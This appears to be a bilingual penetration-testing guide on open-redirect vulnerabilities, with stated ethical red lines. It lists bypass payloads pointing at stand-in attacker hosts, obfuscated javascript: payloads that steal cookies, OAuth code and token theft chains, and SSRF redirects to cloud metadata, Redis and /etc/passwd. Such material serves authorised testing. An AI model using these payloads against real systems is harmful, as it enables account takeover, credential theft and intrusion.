# open-redirect

# Open Redirect

> 开放重定向单看多低危；优先串 OAuth code/token、SSRF、CSRF Referer、allowlist bypass。  
> 新增 §0 证据门、§2.1 隐藏参数、§3.5 白名单矩阵、§7.5 redirect_uri 矩阵、§10 现代框架、§11 Host、§12 证据/红线；来自 class01/02/04 + OAuth 模块整理。  
> **红线：** 不搭钓鱼页、不收集真实凭据；OAuth 只用自有账号；不拿真实用户 code/token；不 mass scan。

## 0. 先判：值不值 / 证据门

| 形态 | 算成 | 证据 |
|---|---|---|
| 302 Location 到攻击者域，浏览器真跳 | 基础开放重定向 | 请求/响应 Location + 浏览器地址 |
| OAuth `redirect_uri` 链把 code/token 送到控制域 | 账号接管/令牌窃取 | 自有账号 code/token 到控制域并能换/用 |
| 服务端跟随跳转到内网/元数据 | SSRF | 服务端回连/元数据正文 |
| 跳转保留 Referer 绕过 CSRF | CSRF | 敏感写操作前后状态 |
| 只 200 页面有外链/302 登录页/同域跳转 | 不算 | — |

**开放重定向单独多低危**，优先串链；落不落只认 `vuln-report-format`。  
**假点：** 302 到登录页、同域、allowlist 拒、JS sink 没执行、`Location: javascript:` 在 302（浏览器不跑）、只 200 页面有链接。  
**红线：** 不搭钓鱼页/不收真实凭据；OAuth 只用自有测试账号；不拿真实用户 code/token；不 mass scan。

## 1. CORE CONCEPT

Open redirect occurs when an application redirects users to a URL derived from user input without validation. The trusted domain acts as a "launchpad" for phishing or token theft.

```
https://trusted.com/redirect?url=https://evil.com
→ User sees trusted.com in the link → clicks → lands on evil.com
```

---

## 2. FINDING REDIRECT PARAMETERS

### Common Parameter Names

```text
?url=           ?redirect=      ?next=          ?dest=
?destination=   ?redir=         ?return=        ?returnUrl=     ?backUrl=
?go=            ?forward=       ?target=        ?out=
?continue=      ?link=          ?view=          ?to=
?ref=           ?callback=      ?path=          ?rurl=
```

### Server-Side Sinks

```
HTTP 301/302 Location header
PHP: header("Location: $input")
Python: redirect(input)
Java: response.sendRedirect(input)
Node: res.redirect(input)
```

### Client-Side (JavaScript) Sinks

```javascript
window.location = input
window.location.href = input
window.location.replace(input)
window.open(input)
document.location = input
```

### 2.1 从 JS/API/回包找隐藏跳转参数

- **JS grep：** `location.href=`、`location.replace`、`location.assign`、`window.open`、`router.push`、`navigate(`、`redirect(`、`redirectTo`、`returnUrl`、`redirect_uri`、`next`、`continue`、`backUrl`、`callback`。  
- **API/回包：** `Location`、`redirectUrl`、`jumpUrl`、`loginUrl`、`oauthUrl`、`return_url`。  
- **HTML：** hidden input、meta refresh、`<a href>`；只有自动导航/3xx 才算。  
- 参数名不是白名单；从 JS/抓包/文档/错误页找。只 200 页面有链接/内部 SPA 路由 → 不算。

---

## 3. FILTER BYPASS TECHNIQUES

| Validation | Bypass |
|---|---|
| Checks if URL starts with `/` | `//evil.com` (protocol-relative) |
| Checks domain contains `trusted.com` | `evil.com?trusted.com` or `trusted.com.evil.com` |
| Blocks `http://` | `//evil.com`, `https://evil.com`, `\/\/evil.com` |
| Checks URL starts with `https://trusted.com` | `https://trusted.com@evil.com` (userinfo) |
| Regex `^/[^/]` (relative only) | `/\evil.com` (backslash treated as path in some browsers) |
| Django `endswith('target.com')` | `http://evil.com/www.target.com` — URL path ends with target domain |
| Whitelist by domain suffix | Subdomain takeover on `*.trusted.com` |

```text
# Protocol-relative:
//evil.com

# Userinfo bypass:
https://trusted.com@evil.com

# Backslash trick:
/\evil.com
/\/evil.com

# URL encoding:
https://trusted.com/%2F%2Fevil.com

# Django endswith bypass:
http://evil.com/www.target.com
http://evil.com?target.com

# Trusted site double-redirect (e.g., via Baidu link service):
https://link.target.com/?url=http://evil.com

# Special character confusion:
http://evil.com#@trusted.com        # fragment as authority
http://evil.com?trusted.com         # query string confusion
http://trusted.com%00@evil.com      # null byte truncation

# Tab/newline/CR in URL (browser ignores whitespace, 拆开字面 javascript:):
java%09script:alert(1)
java%0dscript:window[`ev`%2b`al`](window[`at`%2b`ob`](`ZG9jdW1lbnQud3JpdGUoYWxlcnQoMSkp`))
java%0dscript:window[`ale`%2b`rt`](1)
# %0d/%0a/%09 都能拆；%2b 是 +；反引号拼任意关键字（ev+al / at+ob / ale+rt）。先用拼 alert 探协议通不通；打 SRC 换 document.write(document.cookie) 或它的 Base64
```

### 3.5 白名单/解析差矩阵（系统化）

| 校验写法 | 先试 |
|---|---|
| `startsWith('https://trusted.com')` | `https://trusted.com.evil.com`、`https://trusted.com@evil.com`、`https://trusted.com%2f@evil.com`、`https://trusted.com\@evil.com` |
| `endsWith('trusted.com')` | `https://evil.com/trusted.com`、`https://evil.com?trusted.com`、`https://evil.com#trusted.com` |
| `includes('trusted.com')` | 同上 + `https://trusted.com.evil.com`、`https://evil.com/trusted.com` |
| 精确 host 白名单 | `//evil.com`、`/\evil.com`、`\/\/evil.com`、`https:////evil.com`、`https:evil.com`、`https://trusted.com:443@evil.com`、`%00` |
| 正则 `^/` 相对路径 | `//evil.com`、`/%2f%2fevil.com`、`/%5cevil.com`、`///evil.com`、`////evil.com` |
| 子域白名单 | `evil.trusted.com`（子域接管）、`trusted.com.evil.com` |
| IDN/Unicode 点 | `trusted。com`（U+3002）、`trusted．com`（U+FF0E）、同形字 |
| userinfo/fragment/query | `https://trusted.com@evil.com`、`https://evil.com#@trusted.com`、`https://evil.com?trusted.com` |
| 双重编码 | `%252f%252f`、`%252e`、`%2f%2f` |
| CRLF/头注入 | `%0d%0aLocation:%20https://evil.com`（响应拆分，走 `crlf-injection-test.md`） |

**证明：** 用真实浏览器打开，确认地址栏真的到外域；不同客户端/库规范化不同，不能只看 Location 字符串。  
**假点：** 校验器拒绝；浏览器仍停在同域；只 200 页面有链接；`Location: javascript:` 在 302 浏览器不执行。

---

## 4. EXPLOITATION CHAINS

### Phishing Amplification

Attacker sends: `https://bigbank.com/redirect?url=https://bigbank-login.evil.com`
Victim sees `bigbank.com` → clicks → enters credentials on clone site.

### OAuth Token Theft

If OAuth `redirect_uri` allows open redirect on the authorized domain:
```
/authorize?redirect_uri=https://trusted.com/redirect?url=https://evil.com
→ Authorization code or token appended to evil.com URL
→ Attacker captures token from URL fragment or query
```

### CSRF Referer Bypass

Some CSRF protections check `Referer` header contains trusted domain:
```
1. Attacker page links to: https://trusted.com/redirect?url=https://trusted.com/change-email
2. Redirect preserves Referer from trusted.com
3. CSRF protection passes because Referer = trusted.com
```

### SSRF via Redirect

When server follows redirects:
```
?url=https://attacker.com/redirect-to-internal
# attacker.com returns 302 → http://169.254.169.254/
# Server follows redirect → SSRF to metadata endpoint
```

---

## 5. TESTING CHECKLIST

```
□ Identify all URL parameters that trigger redirects
□ Test external domain: ?url=https://evil.com
□ Test protocol-relative: ?url=//evil.com
□ Test userinfo bypass: ?url=https://trusted.com@evil.com
□ Test backslash: ?url=/\evil.com
□ Test JavaScript sink: ?url=javascript:alert(1) / ?backUrl=javascript%3Adocument.write(document.cookie)
  （字面 javascript: 被拦时冒号改 %3A。证明用 document.write(document.cookie)，别只 alert(1)。
  前端 location.href / <a href> 才执行；HTTP 302 的 Location 写 javascript: 浏览器通常不跑，那只是开放跳转不是 XSS）
□ Check OAuth flows for redirect_uri open redirect
□ Verify if redirect preserves auth tokens in URL
```

---

## 6. TABNABBING (REVERSE TABNABBING)

### Concept

When a link opens a new tab with `target="_blank"` WITHOUT `rel="noopener"`:

- The new page can access `window.opener`
- It can redirect the ORIGINAL page: `window.opener.location = "https://phishing.com/login"`
- User returns to "original" tab → sees fake login page → enters credentials

### Detection

```html
<!-- Vulnerable: -->
<a href="https://external.com" target="_blank">Click here</a>

<!-- Safe: -->
<a href="https://external.com" target="_blank" rel="noopener noreferrer">Click here</a>
```

### Exploitation

```javascript
// On the attacker-controlled page (opened via target="_blank"):
if (window.opener) {
    window.opener.location = "https://phishing.com/fake-login.html";
}
```

### Where to Look

- User-generated content with links (forums, comments, profiles)
- `target="_blank"` links to external domains
- PDF viewers, document previews opening in new tabs

> 现代 Chrome/Safari 对 `target="_blank"` 默认 `noopener`；reverse tabnabbing 多数不复现，只有旧浏览器/显式 `opener` 才成立。不单独当高危。

---

## 7. OPEN REDIRECT → OAUTH TOKEN THEFT (DETAILED CHAINS)

### 7.1 OAuth Implicit Flow

In the implicit flow, the access token is returned in the URL fragment (`#access_token=...`). If `redirect_uri` allows an open redirect on the authorized domain:

```text
/authorize?response_type=token
  &client_id=CLIENT
  &redirect_uri=https://target.com/callback/../redirect?url=https://evil.com
  &scope=read

Flow:
1. User authenticates → authorization server redirects to:
   https://target.com/redirect?url=https://evil.com#access_token=SECRET
2. Open redirect fires → browser navigates to:
   https://evil.com#access_token=SECRET
3. Attacker page reads location.hash → captures access token
```

### 7.2 Authorization Code Flow

The authorization code is sent as a query parameter. If the redirect chain preserves query parameters:

```text
/authorize?response_type=code
  &client_id=CLIENT
  &redirect_uri=https://target.com/callback%2f..%2fredirect%3furl%3dhttps://evil.com

Flow:
1. Authorization server validates redirect_uri prefix → matches https://target.com/
2. Redirects to: https://target.com/redirect?url=https://evil.com&code=AUTH_CODE
3. Open redirect sends victim to: https://evil.com?code=AUTH_CODE
4. Attacker exchanges code for access token
```

### 7.3 OIDC id_token Fragment Leak

```text
/authorize?response_type=id_token
  &client_id=CLIENT
  &redirect_uri=https://target.com/cb
  &nonce=NONCE

If redirect_uri points to open redirect endpoint:
→ id_token in fragment sent to attacker
→ Attacker has signed identity assertion
→ Can authenticate as victim on any RP accepting this IdP
```

### 7.4 redirect_uri validation bypass patterns

```text
redirect_uri=https://target.com/callback/../open-redirect?url=evil.com
redirect_uri=https://target.com/callback?next=https://evil.com
redirect_uri=https://target.com/callback%23@evil.com
redirect_uri=https://target.com/callback/../../redirect
redirect_uri=https://target.com/callback#@evil.com
```

### 7.5 redirect_uri 校验矩阵 / 证明边界

| 校验写法 | 先试 |
|---|---|
| 精确匹配 | `https://target.com.evil.com/cb`、`target.com@evil.com`、`target.com%2f@evil.com`、`target.com:443@evil.com` |
| 前缀匹配 | `target.com.evil.com`、`target.com@evil.com`、`target.com%00.evil.com` |
| 后缀匹配 | `evil.com/target.com`、`evil.com?target.com`、`evil.com#target.com` |
| 路径校验 | `callback/../redirect?url=https://evil.com`、`callback%2f..%2fredirect%3furl%3dhttps://evil.com`、`callback?next=https://evil.com` |
| fragment | `callback#@evil.com`、`callback#https://evil.com` |
| 嵌套跳转 | `callback?redirect_uri=https://evil.com`、`callback?url=https://evil.com` |
| 编码/大小写 | 双编码 `%252f`/`%2540`、Unicode 点、大小写混用 |
| 子域 | `evil.target.com`（子域接管）、`target.com.evil.com` |

**测试：** 有自有 OAuth client 就用自有 client；没有就用自有测试账号。只改 `redirect_uri`，看 IdP 报错/Location；再用自己控制域接 code/token。  
**算成：** code/token 到控制域，且能在自有账号上换/用（implicit 读 fragment；code 换 token）。  
**假点：** IdP 精确匹配；code 绑 `redirect_uri`/PKCE/state；没有 token；只回登录页；跳回 target 域。  
**红线：** 不拿真实用户 code/token；不搭钓鱼页；只用自己的测试账号；证明即停。细节走 `oauth-jwt-test.md`。

---

## 8. OPEN REDIRECT → SSRF CHAIN

### Server-side redirect following

When a server-side component follows HTTP redirects (e.g., URL preview, link unfurler, webhook, image fetcher):

```text
1. Submit URL to server-side fetcher: http://attacker.com/redirect
2. attacker.com responds: 302 Location: http://169.254.169.254/latest/meta-data/
3. Server follows redirect → SSRF to cloud metadata endpoint
4. Response (IAM credentials) returned to attacker or visible in preview
```

### Multi-hop redirect for filter bypass

```text
1. Server blocks direct requests to 169.254.169.254
2. Submit: http://attacker.com/r1
3. r1 → 302 → http://attacker.com/r2  (same domain, passes filter)
4. r2 → 302 → http://169.254.169.254/ (internal, filter not re-checked)
```

### DNS rebinding variant

```text
1. attacker.com resolves to attacker's public IP (TTL=0)
2. Server resolves attacker.com → public IP → passes SSRF filter
3. Connection established, but HTTP redirect points to attacker.com again
4. Second DNS resolution: attacker.com now resolves to 169.254.169.254
5. Server follows redirect to internal address
```

### Scope escalation via redirect protocols

```text
http://attacker.com/redirect → gopher://127.0.0.1:6379/...  (Redis SSRF)
http://attacker.com/redirect → file:///etc/passwd            (local file read)
http://attacker.com/redirect → dict://127.0.0.1:11211/       (Memcached)
```

Not all HTTP clients follow cross-protocol redirects, but `curl` (default) and some libraries do.

---

## 9. URL PARSER CONFUSION FOR REDIRECT BYPASS

When a redirect validation function parses the URL differently from the browser or server that ultimately processes it:

### Protocol-relative URL

```text
//attacker.com
→ Browser: https://attacker.com (inherits current page protocol)
→ Some validators: relative path "/attacker.com" (wrong)
```

### Backslash confusion

```text
\/\/attacker.com
/\/attacker.com
→ Many browsers normalize \ to / in URLs
→ Validators treating \ as path character may allow it
```

### Userinfo section abuse

```text
//attacker.com\@target.com
→ Browser: navigates to attacker.com (@ is userinfo delimiter)
→ Validator sees "target.com" in the string → passes allowlist check

//target.com@attacker.com
→ Browser: userinfo=target.com, host=attacker.com
→ Validator checks "starts with target.com" → passes

https://target.com%2F@attacker.com
→ URL-decoded: target.com/ as userinfo, host=attacker.com
```

### Double encoding

```text
//attacker%252ecom
→ First decode: //attacker%2ecom (passes validator)
→ Second decode (by server/browser): //attacker.com (actual redirect)
```

### CRLF injection + redirect

```text
/%0d%0aLocation:%20https://attacker.com
→ If server reflects the path in a header context:
   HTTP/1.1 302 Found
   Location: /
   Location: https://attacker.com  ← injected header wins
```

### Fragment confusion

```text
https://target.com#@attacker.com
→ Browser: host=target.com, fragment=@attacker.com
→ But some JS-based redirects: window.location = url → may process differently

https://attacker.com#.target.com
→ Validator: sees "target.com" in string → passes
→ Browser: navigates to attacker.com (fragment ignored in navigation)
```

### Special characters

```text
https://attacker.com%E3%80%82target.com
→ Unicode ideographic full stop (U+3002) — some parsers treat as dot
→ Browser may normalize differently than validator

https://attacker。com    (U+3002 fullwidth period)
https://attacker．com    (U+FF0E fullwidth full stop)
```

### Combined URL parser differential table

| Payload | Validator Sees | Browser Navigates To |
|---------|---------------|---------------------|
| `//evil.com` | Relative path | `https://evil.com` |
| `\/\/evil.com` | Path `\/\/evil.com` | `https://evil.com` |
| `//evil.com\@target.com` | Contains `target.com` | `https://evil.com` |
| `//target.com@evil.com` | Starts with `target.com` | `https://evil.com` |
| `/%0d%0aLocation: https://evil.com` | Path string | Header injection → redirect |
| `//evil%252ecom` | `evil%2ecom` (not a domain) | `evil.com` (after double decode) |

## 10. 现代框架 / 客户端路由

| 栈 | 常见 sink |
|---|---|
| Spring | `response.sendRedirect` / `RedirectView` |
| Django | `HttpResponseRedirect` / `redirect()` |
| Rails | `redirect_to` |
| Laravel | `redirect()->away()` / `Redirect::to()` |
| Express | `res.redirect()` |
| Flask | `redirect()` |
| PHP | `header('Location: ...')` |
| React Router | `navigate()` / `<Navigate to>` |
| Vue Router | `router.push/replace` |
| Angular | `router.navigateByUrl` |
| Next/Nuxt | `redirect()` / `router.push` / `navigateTo` |

> 只有参数真的进 sink 才算。`javascript:` 只在客户端 sink 执行；302 的 `Location: javascript:` 浏览器通常不跑；`data:` 顶层导航现代浏览器多拦截；`file:`/`gopher:` 只作服务端 SSRF。  
> 假点：路由守卫拦住；只是内部路由；页面有链接但不自动跳；`sink` 没执行。

## 11. Host 头 / 反代跳转

- 跳转 URL 由 `Host`/`X-Forwarded-Host` 拼：密码重置、OAuth 授权地址、登录后回跳。  
- 改 Host/XFH，看 `Location` 是否变外域；邮件里的重置链是否跟。  
- 算成：Location/邮件链接真到你的域；只反射 Host 不算。  
- 细节走 `http-host-header-test.md`、`authbypass-test.md`「Host 毒重置信」。

## 12. 证据 / 假点 / 红线

| 算成 | 不算 |
|---|---|
| 302 Location 外域 + 浏览器真跳 | 302 登录页/同域跳转 |
| OAuth code/token 到控制域 + 自有账号可用 | 只 authorize 页变/只回登录页 |
| 服务端跟到内网/元数据 | 只客户端跳/不跟 302 |
| Referer 绕过 + 敏感写操作成功 | 只跳转、无写操作 |
| 只 200 外链/JS 没执行/allowlist 拒 | — |

**红线：** 不搭钓鱼页、不收真实凭据；OAuth 只用自有测试账号；不拿真实用户 code/token；不 mass scan；CRLF/响应拆分不影响他人；证明即停。  
**报告：** 只认 `vuln-report-format`；基础开放重定向按最终链定级，不硬抬 OAuth 高危；写清请求/响应 Location、浏览器跳转、自有账号 token 证据。

## 13. 相关模块

- OAuth/JWT：`oauth-jwt-test.md`
- CSRF Referer：`csrf-test.md`
- SSRF：`ssrf-test.md`
- Host 头：`http-host-header-test.md`
- 认证/重置：`authbypass-test.md`
- XSS/JS sink：`xss-test.md`
- 隐藏参数/JS：`js-reverse-guide.md`
- 移动/深链：按端侧抓包；跳转链走 `oauth-jwt-test.md` / `authbypass-test.md`
